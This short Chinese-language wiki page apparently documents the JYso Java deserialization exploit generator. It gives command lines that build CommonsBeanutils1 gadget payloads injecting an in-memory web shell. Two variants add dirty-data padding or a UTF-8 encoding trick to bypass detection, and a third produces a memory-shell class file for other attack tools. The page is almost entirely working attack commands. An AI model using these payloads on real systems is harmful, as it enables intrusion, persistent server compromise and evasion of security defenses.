# Welcome to the JYso wiki!

----------

POC检测到反序列化，但是利用失败时,可以把Payload换成以下来试试Bypass：

+ 脏数据
```
java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -dt 1 -dl 50000
```

+ UTF-8编码强特征
```
java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -utf
```

---

生成内存马类文件，来配合别的工具利用。

```
java -jar JYso-[version].jar -y -g [Gadget] -p "[E-EX-MS-MemShellClass]" -gen
```